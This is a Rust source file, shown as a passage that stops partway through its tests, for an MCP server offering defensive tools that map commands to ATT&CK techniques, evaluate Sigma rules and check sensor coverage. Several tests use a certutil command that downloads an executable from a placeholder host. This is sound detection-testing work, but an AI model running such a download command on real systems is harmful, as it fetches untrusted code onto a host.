//! The MCP server: six tools over opseclint's knowledge base.
//!
//! Every knowledge base is embedded in `opseclint-core` and loaded once at
//! startup, so no tool touches the filesystem or the network. That is partly
//! speed and mostly blast radius: an MCP server takes instructions from a model,
//! and the safest server is one with nothing to reach for. `evaluate_sigma_rule`,
//! `explain_sigma_rule` and `check_feasibility` take rule and config text
//! inline rather than paths for the same reason.

use std::collections::{BTreeSet, HashMap};

use rmcp::handler::server::wrapper::{Json, Parameters};
use rmcp::model::{Implementation, ProtocolVersion, ServerCapabilities, ServerConfig};
use rmcp::schemars::{self, JsonSchema};
use rmcp::{ErrorData, ServerHandler, tool, tool_router};

use opseclint_core::{KnowledgeBase, analyzer, kb, parser, sigma_eval};

use crate::shape::*;

/// What the server tells a client about itself at initialize time.
///
/// The contract paragraph is here rather than only in the tool descriptions
/// because it arrives *before* any tool is called, and because a client that
/// summarizes tool output has usually dropped the tool description by then.
const INSTRUCTIONS: &str = "\
opseclint answers three questions about a command, a script, or an ATT&CK \
technique: which technique(s) it implements, what host telemetry it emits, and \
which detections would fire. Linux/auditd, Windows/Sysmon, macOS/Endpoint \
Security.

Read this before using any result:

1. `indeterminate` is not `no`. Rule evaluation is three-valued. A rule keyed \
on a field a command line cannot carry — ParentImage, a hash, a registry value \
— comes back `indeterminate`, meaning the input could not answer the question. \
Reporting that as \"not detected\" turns an honest abstention into a false \
claim of stealth. Check `verdict_is_conclusive` before using any verdict.

2. An empty result is a statement about coverage, not about the command. The \
knowledge base models a bounded set of actions. No finding means nothing \
modeled matched — never that the action is invisible. Call `describe_coverage` \
to see what is actually modeled before concluding anything from an absence.

3. Detectability is not risk. The 0-100 score says how loudly an action \
surfaces in telemetry. A quiet action is not a safe one and a loud one is not \
a dangerous one.

4. `check_feasibility` is four-valued, and only `dead` is a proof. Given a \
sensor config and Sigma rules, `dead` means the config provably never produces \
what the rule needs; `unknown` means only filtered collection could feed it, \
which is NOT dead; `not_analyzed` means the rule was never checked. Do not \
report an `unknown` or `not_analyzed` rule as one that cannot fire.

Every result carries a `summary` and a `limits` list. They state what the \
answer does not establish. Carry them into whatever you report.

This tool describes detectability only — what a defender would see. It does \
not provide evasion guidance and will not help make an action quieter.";

/// Arguments to `analyze_command`.
#[derive(Debug, serde::Deserialize, JsonSchema)]
pub struct AnalyzeArgs {
    /// The command, script, or playbook to analyze. Multi-line input is
    /// analyzed line by line, honoring continuations and here-docs.
    pub command: String,
    /// Which platform's telemetry model to analyze against.
    pub platform: PlatformArg,
}

/// Arguments to `lookup_technique`.
#[derive(Debug, serde::Deserialize, JsonSchema)]
pub struct LookupArgs {
    /// An ATT&CK technique id, with or without a sub-technique: `T1059` or
    /// `T1059.001`. A bare parent id also returns its sub-techniques. Anything
    /// that is not this shape is rejected rather than answered — including the
    /// Sigma tag spelling `attack.t1059` — so an empty result always means
    /// "not modeled" and never "you mistyped it".
    pub technique_id: String,
    /// Restrict to one platform. Omit to search all three.
    pub platform: Option<PlatformArg>,
}

/// Arguments to `evaluate_sigma_rule`.
#[derive(Debug, serde::Deserialize, JsonSchema)]
pub struct EvaluateArgs {
    /// The full text of a Sigma rule, as YAML.
    pub rule: String,
    /// The command line to evaluate the rule against.
    pub command: String,
    /// Which platform's telemetry model to evaluate under.
    pub platform: PlatformArg,
}

/// Arguments to `explain_sigma_rule`.
#[derive(Debug, serde::Deserialize, JsonSchema)]
pub struct ExplainArgs {
    /// The full text of one Sigma rule, as YAML.
    pub rule: String,
    /// The platform to evaluate under when the rule's `logsource.product`
    /// does not name one. Omit to use the rule's own (Linux if it has none).
    pub platform: Option<PlatformArg>,
    /// Your own known-benign command lines, one per entry, to measure the
    /// rule's false-positive surface against alongside the built-in corpus.
    #[serde(default)]
    pub benign_commands: Vec<String>,
}

/// Bound on `explain_sigma_rule` input.
const MAX_EXPLAIN_LINES: usize = 10_000;

/// Arguments to `describe_coverage`.
#[derive(Debug, serde::Deserialize, JsonSchema)]
pub struct CoverageArgs {
    /// Restrict to one platform. Omit to describe all three.
    pub platform: Option<PlatformArg>,
}

/// Arguments to `check_feasibility`.
#[derive(Debug, serde::Deserialize, JsonSchema)]
pub struct FeasibilityArgs {
    /// Which sensor `config` configures.
    pub sensor: SensorArg,
    /// The full text of the sensor config: an `audit.rules` file for auditd,
    /// a Sysmon configuration XML for sysmon.
    pub config: String,
    /// Sigma rules to check, each the full YAML text of one rule file. Rules
    /// for another platform than the sensor's are listed under `skipped`.
    pub rules: Vec<String>,
    /// auditd only: whether this pipeline feeds Linux `process_creation`
    /// rules from auditd execve records. Default false, in which case those
    /// rules read `not_analyzed`.
    #[serde(default)]
    pub process_creation_from_auditd: bool,
    /// siem only, and required there: which rules the field list describes,
    /// as `product[/category[/service]]`, comma-separated, one product (e.g.
    /// `windows/process_creation`). Rules outside it read `not_analyzed`.
    #[serde(default)]
    pub siem_scope: Option<String>,
    /// siem only: extra Sigma → SIEM field names, as YAML
    /// (`Image: proc_path` or `Image: [a, b]`), for fields the SIEM renames.
    #[serde(default)]
    pub siem_field_map: Option<String>,
}

/// Bounds on `check_feasibility` input, so one call cannot pin the server.
const MAX_FEASIBILITY_RULES: usize = 5000;
const MAX_FEASIBILITY_CONFIG: usize = 4 * 1024 * 1024;

/// Whether `id` is a well-formed ATT&CK technique id: `T` then four digits,
/// optionally `.` then three more. Expects an already-uppercased, trimmed
/// string.
///
/// Deliberately strict, and it does *not* accept the Sigma tag spelling
/// (`attack.t1059`). Normalizing that would mean guessing at what a caller
/// meant, and the point of validating at all is to keep an absent result
/// meaning exactly one thing.
fn is_technique_id(id: &str) -> bool {
    let (major, sub) = match id.split_once('.') {
        Some((m, s)) => (m, Some(s)),
        None => (id, None),
    };
    let digits_ok = |s: &str, n: usize| s.len() == n && s.bytes().all(|b| b.is_ascii_digit());

    major.starts_with('T')
        && digits_ok(&major[1..], 4)
        && match sub {
            Some(s) => digits_ok(s, 3),
            None => true,
        }
}

/// The server. Holds every platform's knowledge base, loaded once.
#[derive(Clone)]
pub struct Opseclint {
    bases: HashMap<&'static str, std::sync::Arc<KnowledgeBase>>,
    tool_router: rmcp::handler::server::tool::ToolRouter<Self>,
}

impl Opseclint {
    /// Load every platform's knowledge base. Fails only if an embedded base is
    /// malformed, which the test suite rules out — but it is surfaced rather
    /// than unwrapped, because a server that starts with a half-loaded
    /// knowledge base would answer questions it cannot actually answer.
    pub fn new() -> Result<Self, kb::KbError> {
        let mut bases = HashMap::new();
        for p in PlatformArg::ALL {
            bases.insert(p.label(), std::sync::Arc::new(kb::load(p.core())?));
        }
        Ok(Self {
            bases,
            tool_router: Self::tool_router(),
        })
    }

    fn base(&self, p: PlatformArg) -> &KnowledgeBase {
        &self.bases[p.label()]
    }
}

#[tool_router]
impl Opseclint {
    /// Analyze a command for what it emits and what would detect it.
    #[tool(
        name = "analyze_command",
        description = "Resolve a command, script, or playbook to the ATT&CK technique(s) it implements, the host telemetry it emits, and the detections that would fire, with a 0-100 detectability score. An empty result means no MODELED action matched — it is not evidence the command is invisible. Describes detectability only; gives no evasion guidance."
    )]
    fn analyze_command(&self, Parameters(args): Parameters<AnalyzeArgs>) -> Json<AnalyzeOutput> {
        let base = self.base(args.platform);
        let report = analyzer::analyze(&args.command, base);
        let platform = args.platform.label();

        let findings: Vec<FindingOut> = report
            .findings
            .iter()
            .map(|f| FindingOut {
                line: f.line,
                source: f.source.clone(),
                action: f.rule_id.clone(),
                description: f.description.clone(),
                techniques: f
                    .techniques
                    .iter()
                    .map(|t| TechniqueOut {
                        id: t.id.clone(),
                        name: t.name.clone(),
                    })
                    .collect(),
                telemetry: f.telemetry.clone(),
                detections: f
                    .detections
                    .iter()
                    .map(|d| DetectionOut {
                        source: d.source.clone(),
                        rule: d.rule.clone(),
                        confidence: d.confidence.clone(),
                    })
                    .collect(),
                detectability: f.noise,
                detectability_band: f.severity.label().to_string(),
            })
            .collect();

        let mut limits = vec![PREDICTIVE_LIMIT.to_string()];
        if findings.is_empty() {
            limits.push(no_match_limit(platform, base.entries.len()));
        }
        limits.push(
            "Listed detections are the knowledge base's authored claims, not verdicts against a deployed ruleset. Use evaluate_sigma_rule with a rule you actually run to get a measured verdict.".to_string(),
        );

        let summary = if findings.is_empty() {
            format!(
                "No modeled action matched across {} line(s) on {platform}. This says the input is outside the {} actions this knowledge base models — it does NOT mean the command would go unseen.",
                report.lines_analyzed,
                base.entries.len()
            )
        } else {
            format!(
                "{} modeled action(s) matched across {} line(s) on {platform}; loudest detectability {}. Findings cover only what this knowledge base models, and the listed detections are authored claims rather than verdicts against your ruleset.",
                findings.len(),
                report.lines_analyzed,
                report.max_noise
            )
        };

        Json(AnalyzeOutput {
            summary,
            platform: platform.to_string(),
            lines_analyzed: report.lines_analyzed,
            findings,
            limits,
            knowledge_base_note: report.note,
        })
    }

    /// Look up what implements a technique, and what that emits.
    #[tool(
        name = "lookup_technique",
        description = "Given an ATT&CK technique id (`T1059` or `T1059.001`), return the modeled actions that implement it, the host telemetry each emits, and the detections claimed for it, per platform. A platform with no actions means this knowledge base models none for that technique — not that the technique is undetectable there. A malformed id is an error, not an empty result, so an absence always means 'not modeled'."
    )]
    fn lookup_technique(
        &self,
        Parameters(args): Parameters<LookupArgs>,
    ) -> Result<Json<LookupOutput>, ErrorData> {
        let wanted = args.technique_id.trim().to_uppercase();
        // A malformed id must not come back as an ordinary "not modeled"
        // result. `describe_coverage` and every empty result in this crate rest
        // on "absent means unmodeled" being true; if a typo (`T10O5`), a Sigma
        // tag (`attack.t1059`), or an empty string also produces an absence,
        // that guarantee is worthless and a caller cannot tell its own mistake
        // from a real coverage gap.
        if !is_technique_id(&wanted) {
            return Err(ErrorData::invalid_params(
                format!(
                    "`{}` is not an ATT&CK technique id. Expected `T` followed by four digits, optionally a three-digit sub-technique: `T1059` or `T1059.001`.",
                    args.technique_id
                ),
                None,
            ));
        }
        // The knowledge base is written in current ATT&CK ids. A revoked id
        // (`T1070.002`, reissued as `T1685.006` in v19) would otherwise match
        // nothing and come back as "not modeled", which is exactly the false
        // absence the check above exists to prevent. Answer for its
        // replacement, and say so in `limits`.
        let requested = wanted.clone();
        let wanted = opseclint_core::attack::canonical(&wanted);
        // Built once rather than per candidate: this is the inner loop over
        // every entry in every base.
        let sub_prefix = format!("{wanted}.");

        let targets: Vec<PlatformArg> = match args.platform {
            Some(p) => vec![p],
            None => PlatformArg::ALL.to_vec(),
        };

        let mut platforms = Vec::new();
        let mut total = 0usize;
        for p in targets {
            let base = self.base(p);
            let actions: Vec<ActionOut> = base
                .entries
                .iter()
                .filter(|e| {
                    e.techniques.iter().any(|t| {
                        // A bare parent id also matches its sub-techniques, so
                        // `T1059` finds `T1059.001`. The dot guard keeps
                        // `T1059` from matching an unrelated `T10591`.
                        t.id.eq_ignore_ascii_case(&wanted)
                            || t.id.to_uppercase().starts_with(&sub_prefix)
                    })
                })
                .map(|e| ActionOut {
                    action: e.id.clone(),
                    description: e.description.clone(),
                    example: e.representative_line(),
                    telemetry: e.telemetry.clone(),
                    detections: e
                        .detections
                        .iter()
                        .map(|d| DetectionOut {
                            source: d.source.clone(),
                            rule: d.rule.clone(),
                            confidence: d.confidence.clone(),
                        })
                        .collect(),
                    detectability: e.noise,
                })
                .collect();
            total += actions.len();
            platforms.push(PlatformMatches {
                platform: p.label().to_string(),
                actions,
            });
        }

        let mut limits = vec![
            "Coverage here is opseclint's knowledge base, not ATT&CK itself. A technique with no modeled action is one this project has not modeled — draw no conclusion about whether it is detectable in your environment.".to_string(),
        ];
        if wanted != requested {
            limits.push(format!(
                "`{requested}` is a revoked ATT&CK id; MITRE reissued it as `{wanted}`, and these results are for `{wanted}`."
            ));
        }
        let empty: Vec<&str> = platforms
            .iter()
            .filter(|p| p.actions.is_empty())
            .map(|p| p.platform.as_str())
            .collect();
        if !empty.is_empty() {
            limits.push(format!(
                "No modeled action for {wanted} on: {}. Call describe_coverage for what those bases do model.",
                empty.join(", ")
            ));
        }

        let summary = if total == 0 {
            format!(
                "{wanted} is not modeled in any knowledge base searched. That is a gap in opseclint's coverage, NOT a finding that the technique is undetectable."
            )
        } else {
            format!(
                "{total} modeled action(s) implement {wanted} across the platform(s) searched. Listed detections are authored claims, not verdicts against a deployed ruleset."
            )
        };

        Ok(Json(LookupOutput {
            summary,
            technique_id: requested,
            platforms,
            limits,
        }))
    }

    /// Evaluate a Sigma rule against a command, three-valued.
    #[tool(
        name = "evaluate_sigma_rule",
        description = "Evaluate a Sigma rule's actual detection/condition logic against a command line. Returns THREE-VALUED: fires, no_fire, or indeterminate. `indeterminate` means the command line could not answer the question (the rule keys on a field it cannot carry) and MUST NOT be reported as 'not detected'. Check verdict_is_conclusive before using the verdict."
    )]
    fn evaluate_sigma_rule(
        &self,
        Parameters(args): Parameters<EvaluateArgs>,
    ) -> Result<Json<EvaluateOutput>, ErrorData> {
        let rule = sigma_eval::parse_rule(&args.rule).ok_or_else(|| {
            ErrorData::invalid_params(
                "could not parse that as a Sigma rule: it must be YAML with a `detection:` block and a `condition:`",
                None,
            )
        })?;
        let cmd: parser::Command = parser::parse_line(&args.command)
            .into_iter()
            .next()
            .ok_or_else(|| {
                ErrorData::invalid_params("`command` did not parse into a command line", None)
            })?;

        let verdict = sigma_eval::evaluate(&rule, &cmd, args.platform.core());
        let outcome: VerdictOut = verdict.outcome.into();
        let conclusive = outcome != VerdictOut::Indeterminate;

        let undetermined = (!conclusive).then(|| UndeterminedBecause {
            missing_fields: verdict.missing_fields.clone(),
            blocking_modifiers: verdict.blocking_modifiers.clone(),
            asserts_field_absent: verdict.null_value_match,
        });

        let mut limits = vec![PREDICTIVE_LIMIT.to_string()];
        let summary = match outcome {
            VerdictOut::Fires => format!(
                "'{}' WOULD fire on this command under {}. This is a verdict about the rule's logic, not a guarantee your pipeline collects the fields it needs.",
                rule.title,
                args.platform.label()
            ),
            VerdictOut::NoFire => format!(
                "'{}' would NOT fire on this command under {}. This is a real negative: the rule's condition is unsatisfied on fields the command line does supply.",
                rule.title,
                args.platform.label()
            ),
            VerdictOut::Indeterminate => {
                limits.push(
                    "This verdict is NOT a negative. Do not report this command as undetected by this rule — the question was unanswerable from a command line, which is a different statement.".to_string(),
                );
                if !verdict.missing_fields.is_empty() {
                    limits.push(format!(
                        "Supply a recorded host event carrying {} and this rule can be decided.",
                        verdict.missing_fields.join(", ")
                    ));
                }
                format!(
                    "'{}' could NOT be decided against a command line under {}. The verdict is indeterminate, which means unanswerable — not 'would not fire'.",
                    rule.title,
                    args.platform.label()
                )
            }
        };

        Ok(Json(EvaluateOutput {
            summary,
            rule_id: rule.id.clone(),
            rule_title: rule.title.clone(),
            verdict: outcome,
            verdict_is_conclusive: conclusive,
            undetermined_because: undetermined,
            limits,
        }))
    }

    /// Explain one Sigma rule: its trigger shapes and its false-positive
    /// surface.
    #[tool(
        name = "explain_sigma_rule",
        description = "Explain one Sigma rule: the ways its condition can be satisfied (each with the host-only fields it needs and, where one can be built, an example command line the evaluator confirms fires), which modeled attack commands it fires on, and which lines of a known-benign corpus (built-in, plus your own benign_commands) it fires on. Evaluation is three-valued: `indeterminate` lines are undecided, NOT spared. A shape without an example may still be reachable."
    )]
    fn explain_sigma_rule(
        &self,
        Parameters(args): Parameters<ExplainArgs>,
    ) -> Result<Json<ExplainOutput>, ErrorData> {
        use opseclint_core::explain;
        if args.benign_commands.len() > MAX_EXPLAIN_LINES {
            return Err(ErrorData::invalid_params(
                format!("at most {MAX_EXPLAIN_LINES} benign_commands per call"),
                None,
            ));
        }
        let fallback = args.platform.unwrap_or(PlatformArg::Linux).core();
        let ex = explain::explain(&args.rule, fallback).map_err(|e| {
            ErrorData::invalid_params(format!("could not explain that rule: {e}"), None)
        })?;
        let label = match ex.platform {
            opseclint_core::Platform::LinuxAuditd => PlatformArg::Linux,
            opseclint_core::Platform::WindowsSysmon => PlatformArg::Windows,
            opseclint_core::Platform::MacosEs => PlatformArg::Macos,
        };
        let known = explain::known_actions(&ex.rule, self.base(label), ex.platform);
        let benign = explain::run_corpus(
            &ex.rule,
            explain::benign_corpus(ex.platform)
                .iter()
                .map(|l| ("benign".to_string(), (*l).to_string())),
            ex.platform,
        );
        let yours = (!args.benign_commands.is_empty()).then(|| {
            explain::run_corpus(
                &ex.rule,
                args.benign_commands
                    .iter()
                    .enumerate()
                    .map(|(i, l)| (format!("input:{}", i + 1), l.clone())),
                ex.platform,
            )
        });

        let decidable = ex
            .shapes
            .iter()
            .filter(|s| s.decidable_from_command_line)
            .count();
        let fp = benign.fires.len() + yours.as_ref().map_or(0, |r| r.fires.len());
        let summary = format!(
            "'{}' has {} way(s) to fire under {}; {decidable} can be decided from a command line alone. It fires on {} modeled attack command(s) and on {fp} benign line(s).",
            ex.title,
            ex.shapes.len(),
            label.label(),
            known.fires.len(),
        );
        let mut limits = vec![
            PREDICTIVE_LIMIT.to_string(),
            "The built-in benign corpus is a few dozen ordinary admin and developer commands. Zero hits there is a smoke test, not a false-positive rate; pass your own command history as benign_commands for one that means something.".to_string(),
            "A shape with no example is not proven unreachable: no line could be built from its values, or it needs host telemetry or a regex.".to_string(),
        ];
        if benign.indeterminate > 0 || yours.as_ref().is_some_and(|r| r.indeterminate > 0) {
            limits.push(
                "Some benign lines were indeterminate. They are undecided, not spared: do not count them as lines the rule would not fire on.".to_string(),
            );
        }
        if !ex.undefined_searches.is_empty() {
            limits.push(format!(
                "The condition names search(es) the rule does not define ({}); those never match.",
                ex.undefined_searches.join(", ")
            ));
        }

        Ok(Json(ExplainOutput {
            summary,
            rule_id: ex.id.clone(),
            rule_title: ex.title.clone(),
            platform: label.label().to_string(),
            condition: ex.condition.clone(),
            shapes: ex
                .shapes
                .iter()
                .map(|s| ShapeOut {
                    requires: s.requires.clone(),
                    excludes: s.excludes.clone(),
                    host_fields: s.host_fields.clone(),
                    filter_host_fields: s.filter_host_fields.clone(),
                    unevaluable_modifiers: s.unevaluable_modifiers.clone(),
                    decidable_from_command_line: s.decidable_from_command_line,
                    example: s.example.clone(),
                })
                .collect(),
            shapes_truncated: ex.shapes_truncated,
            undefined_searches: ex.undefined_searches.clone(),
            known_actions: known.into(),
            benign_corpus: benign.into(),
            your_commands: yours.map(Into::into),
            author_falsepositives: ex.falsepositives.clone(),
            limits,
        }))
    }

    /// Which rules can never fire under a sensor config.
    #[tool(
        name = "check_feasibility",
        description = "Given a sensor config (auditd audit.rules or a Sysmon config XML), or a SIEM's indexed field list (sensor `siem`, with `siem_scope`), and Sigma rules as text, report which rules can never fire because the config never produces the records they need, or the SIEM never indexed a field they need. FOUR-VALUED: dead (proven), live (records collected; can fire, not will), unknown (filtered collection only — NOT dead), not_analyzed (not checked). Each dead rule cites the config line responsible, or names the missing field. `dead` is a floor: never report an `unknown` rule as blind."
    )]
    fn check_feasibility(
        &self,
        Parameters(args): Parameters<FeasibilityArgs>,
    ) -> Result<Json<FeasibilityOutput>, ErrorData> {
        use opseclint_core::feasibility::{
            Collection, RuleSet, Summary,
            auditd::AuditConfig,
            siem::{FieldList, Scope},
            sysmon::SysmonConfig,
        };
        if args.sensor != SensorArg::Siem
            && (args.siem_scope.is_some() || args.siem_field_map.is_some())
        {
            return Err(ErrorData::invalid_params(
                "`siem_scope` and `siem_field_map` apply to the siem sensor only",
                None,
            ));
        }
        if args.config.len() > MAX_FEASIBILITY_CONFIG {
            return Err(ErrorData::invalid_params(
                format!("`config` is larger than {MAX_FEASIBILITY_CONFIG} bytes"),
                None,
            ));
        }
        if args.rules.len() > MAX_FEASIBILITY_RULES {
            return Err(ErrorData::invalid_params(
                format!("at most {MAX_FEASIBILITY_RULES} rules per call"),
                None,
            ));
        }
        let (cfg, product, platform): (Box<dyn Collection>, &str, &str) = match args.sensor {
            SensorArg::Auditd => (
                Box::new(
                    AuditConfig::parse("audit.rules", &args.config)
                        .with_process_creation(args.process_creation_from_auditd),
                ),
                "linux",
                "Linux",
            ),
            SensorArg::Sysmon => {
                if args.process_creation_from_auditd {
                    return Err(ErrorData::invalid_params(
                        "`process_creation_from_auditd` applies to the auditd sensor only",
                        None,
                    ));
                }
                let c = SysmonConfig::parse("sysmonconfig.xml", &args.config).map_err(|e| {
                    ErrorData::invalid_params(
                        format!("could not read the Sysmon config: {e}"),
                        None,
                    )
                })?;
                (Box::new(c), "windows", "Windows")
            }
            SensorArg::Siem => {
                if args.process_creation_from_auditd {
                    return Err(ErrorData::invalid_params(
                        "`process_creation_from_auditd` applies to the auditd sensor only",
                        None,
                    ));
                }
                let Some(scope) = args.siem_scope.as_deref() else {
                    return Err(ErrorData::invalid_params(
                        "the siem sensor needs `siem_scope` (e.g. `windows/process_creation`): which rules the field list describes",
                        None,
                    ));
                };
                let scopes = Scope::parse_list(scope)
                    .map_err(|e| ErrorData::invalid_params(format!("`siem_scope`: {e}"), None))?;
                let mut list = FieldList::new(scopes);
                list.add_text("fields", &args.config);
                if let Some(map) = &args.siem_field_map {
                    list.add_map_text(map).map_err(|e| {
                        ErrorData::invalid_params(format!("`siem_field_map`: {e}"), None)
                    })?;
                }
                let product: &'static str = match list.product() {
                    "windows" => "windows",
                    "linux" => "linux",
                    "macos" => "macos",
                    other => {
                        return Err(ErrorData::invalid_params(
                            format!(
                                "`siem_scope`: product '{other}' is not windows, linux or macos"
                            ),
                            None,
                        ));
                    }
                };
                (Box::new(list), product, "SIEM")
            }
        };

        let mut set = RuleSet::default();
        let mut skipped = Vec::new();
        for (i, text) in args.rules.iter().enumerate() {
            let name = format!("rules[{i}]");
            let unreadable = set.unreadable;
            if set.add_text(&name, text, product) == 0 {
                skipped.push(if set.unreadable > unreadable {
                    format!("{name}: not a Sigma rule with an `id` and a `title`")
                } else {
                    format!("{name}: logsource.product is not {product}; not checked against this config")
                });
            }
        }

        let assessed: Vec<_> = set.rules.iter().map(|r| (r, cfg.assess(r))).collect();
        let s = Summary::of(assessed.iter().map(|(_, a)| a));
        let rules = assessed
            .iter()
            .map(|(r, a)| FeasibilityRuleOut {
                title: r.title.clone(),
                id: r.id.clone(),
                logsource: r.logsource.label(),
                verdict: a.verdict.into(),
                reasons: a
                    .reasons
                    .iter()
                    .map(|x| match &x.cite {
                        Some(c) => format!("{} ({c})", x.summary),
                        None => x.summary.clone(),
                    })
                    .collect(),
            })
            .collect();

        let analyzed = s.total - s.not_analyzed;
        let summary = if analyzed == 0 {
            format!(
                "None of the {} loaded rule(s) read a log source this {} config describes, so nothing was checked. That says nothing about whether they can fire.",
                s.total,
                cfg.kind()
            )
        } else {
            format!(
                "At least {} of {analyzed} {platform} rule(s) checked can never fire with this {} config; {} can (records collected), and {} are unknown — not dead, only filtered collection could feed them. {} other rule(s) were not analyzed.",
                s.dead,
                cfg.kind(),
                s.live,
                s.unknown,
                s.not_analyzed
            )
        };
        let mut limits: Vec<String> = FEASIBILITY_LIMITS.iter().map(|l| l.to_string()).collect();
        if args.sensor == SensorArg::Siem {
            limits.extend(cfg.notes());
        }
        if !cfg.unmodeled_filters().is_empty() {
            limits.push(format!(
                "{} config filter(s) that drop a slice of events were not compared against rule content (e.g. {}); they never make a rule dead.",
                cfg.unmodeled_filters().len(),
                cfg.unmodeled_filters()[0]
            ));
        }

        Ok(Json(FeasibilityOutput {
            summary,
            sensor: args.sensor,
            counts: FeasibilityCounts {
                dead: s.dead,
                live: s.live,
                unknown: s.unknown,
                not_analyzed: s.not_analyzed,
            },
            rules,
            skipped,
            config_warnings: cfg
                .warnings()
                .iter()
                .map(|(c, m)| format!("{c}: {m}"))
                .collect(),
            notes: cfg.notes(),
            limits,
        }))
    }

    /// Report what the knowledge base actually models.
    #[tool(
        name = "describe_coverage",
        description = "Report what opseclint's knowledge base actually models per platform: how many actions, which ATT&CK techniques, and the base's own collection assumptions. Call this before drawing any conclusion from an empty result elsewhere — it is what distinguishes 'nothing matched' from 'not modeled'."
    )]
    fn describe_coverage(
        &self,
        Parameters(args): Parameters<CoverageArgs>,
    ) -> Json<CoverageOutput> {
        let targets: Vec<PlatformArg> = match args.platform {
            Some(p) => vec![p],
            None => PlatformArg::ALL.to_vec(),
        };

        let platforms: Vec<PlatformCoverage> = targets
            .iter()
            .map(|p| {
                let base = self.base(*p);
                let techniques: BTreeSet<String> = base
                    .entries
                    .iter()
                    .flat_map(|e| e.techniques.iter().map(|t| t.id.clone()))
                    .collect();
                PlatformCoverage {
                    platform: p.label().to_string(),
                    modeled_actions: base.entries.len(),
                    techniques: techniques.into_iter().collect(),
                    note: base.note.clone(),
                }
            })
            .collect();

        let total: usize = platforms.iter().map(|p| p.modeled_actions).sum();
        Json(CoverageOutput {
            summary: format!(
                "{total} modeled action(s) across {} platform(s). This is the whole of what opseclint knows: anything outside these techniques is unmodeled, and an unmodeled action produces no finding regardless of how detectable it really is.",
                platforms.len()
            ),
            platforms,
            limits: vec![
                "This lists what is modeled, not what your environment collects. A modeled action still produces no alert if your sensors do not emit the telemetry it depends on.".to_string(),
                "ATT&CK is far larger than this list. Absence of a technique here is a gap in this project's coverage and nothing more.".to_string(),
            ],
        })
    }
}

// `router = self.tool_router` rather than the macro's default of
// `Self::tool_router()`: the default rebuilds the whole router on every
// tools/list and tools/call, where this uses the one built at startup.
#[rmcp::tool_handler(router = self.tool_router)]
impl ServerHandler for Opseclint {
    fn get_info(&self) -> ServerConfig {
        let mut implementation = Implementation::default();
        implementation.name = "opseclint".into();
        implementation.version = env!("CARGO_PKG_VERSION").into();

        let mut info = ServerConfig::default();
        info.protocol_version = ProtocolVersion::default();
        info.capabilities = ServerCapabilities::builder().enable_tools().build();
        info.server_info = implementation;
        info.instructions = Some(INSTRUCTIONS.to_string());
        info
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn server() -> Opseclint {
        Opseclint::new().expect("embedded knowledge bases load")
    }

    fn analyze(command: &str, platform: PlatformArg) -> AnalyzeOutput {
        server()
            .analyze_command(Parameters(AnalyzeArgs {
                command: command.into(),
                platform,
            }))
            .0
    }

    fn evaluate(rule: &str, command: &str) -> EvaluateOutput {
        server()
            .evaluate_sigma_rule(Parameters(EvaluateArgs {
                rule: rule.into(),
                command: command.into(),
                platform: PlatformArg::Windows,
            }))
            .expect("rule parses")
            .0
    }

    /// A rule keyed on a field a command line cannot carry.
    const PARENT_KEYED: &str = r#"
title: Certutil Spawned By Word
id: 11111111-2222-3333-4444-555555555555
logsource: { category: process_creation, product: windows }
detection:
  selection:
    Image|endswith: '\certutil.exe'
    ParentImage|endswith: '\winword.exe'
  condition: selection
"#;

    /// A rule decidable from the command line alone.
    const IMAGE_KEYED: &str = r#"
title: Certutil URL Cache
id: 66666666-7777-8888-9999-000000000000
logsource: { category: process_creation, product: windows }
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: 'urlcache'
  condition: selection
"#;

    // --- the uncertainty contract ------------------------------------------
    //
    // These are the tests that matter. Everything else in this crate is
    // plumbing; this is the property the server exists to preserve.

    #[test]
    fn an_undecidable_rule_is_indeterminate_and_says_so_three_ways() {
        let out = evaluate(PARENT_KEYED, "certutil -urlcache -f http://x/a.exe a.exe");

        // 1. The verdict itself is the third value, not a negative.
        assert_eq!(out.verdict, VerdictOut::Indeterminate);
        // 2. The one-field check an agent is most likely to branch on.
        assert!(!out.verdict_is_conclusive);
        // 3. The cause is named, so the abstention is actionable.
        let because = out.undetermined_because.expect("cause is populated");
        assert!(
            because.missing_fields.iter().any(|f| f == "ParentImage"),
            "the field that blocked the verdict is named: {:?}",
            because.missing_fields
        );
        // And the prose says it in words, for a reader that keeps only text.
        assert!(out.summary.contains("not 'would not fire'"));
        assert!(
            out.limits.iter().any(|l| l.contains("NOT a negative")),
            "limits state plainly that this is not a negative"
        );
    }

    #[test]
    fn a_real_negative_is_distinguishable_from_an_abstention() {
        // The same rule set, a command that genuinely fails the condition:
        // this must come back no_fire and conclusive, or the three-valued
        // logic collapses into "everything is uncertain" and is worthless.
        let out = evaluate(IMAGE_KEYED, "whoami");
        assert_eq!(out.verdict, VerdictOut::NoFire);
        assert!(out.verdict_is_conclusive);
        assert!(out.undetermined_because.is_none());

        let fires = evaluate(IMAGE_KEYED, "certutil -urlcache -f http://x/a.exe a.exe");
        assert_eq!(fires.verdict, VerdictOut::Fires);
        assert!(fires.verdict_is_conclusive);
    }

    #[test]
    fn an_empty_analysis_says_unmodeled_rather_than_unseen() {
        let out = analyze("echo hello world", PlatformArg::Linux);
        assert!(out.findings.is_empty());
        assert!(
            out.limits
                .iter()
                .any(|l| l.contains("NOT evidence") && l.contains("describe_coverage")),
            "an empty result points at coverage, not stealth: {:?}",
            out.limits
        );
        assert!(out.summary.contains("does NOT mean"));
    }

    #[test]
    fn every_tool_result_carries_limits() {
        // The invariant the whole shape module rests on: there is no code path
        // that returns an answer with nothing said about what it does not
        // establish. A future tool that forgets this should fail here.
        let s = server();
        assert!(!analyze("whoami", PlatformArg::Linux).limits.is_empty());
        assert!(
            !analyze("certutil -urlcache -f http://x/a a", PlatformArg::Windows)
                .limits
                .is_empty()
        );
        assert!(
            !evaluate(IMAGE_KEYED, "certutil -urlcache -f http://x/a a")
                .limits
                .is_empty()
        );
        assert!(
            !s.lookup_technique(Parameters(LookupArgs {
                technique_id: "T1059".into(),
                platform: None,
            }))
            .expect("a well-formed id")
            .0
            .limits
            .is_empty()
        );
        assert!(
            !feasibility(SensorArg::Auditd, "", &[IMAGE_KEYED])
                .limits
                .is_empty()
        );
        assert!(
            !s.describe_coverage(Parameters(CoverageArgs { platform: None }))
                .0
                .limits
                .is_empty()
        );
    }

    // --- check_feasibility --------------------------------------------------

    fn feasibility(sensor: SensorArg, config: &str, rules: &[&str]) -> FeasibilityOutput {
        server()
            .check_feasibility(Parameters(FeasibilityArgs {
                sensor,
                config: config.into(),
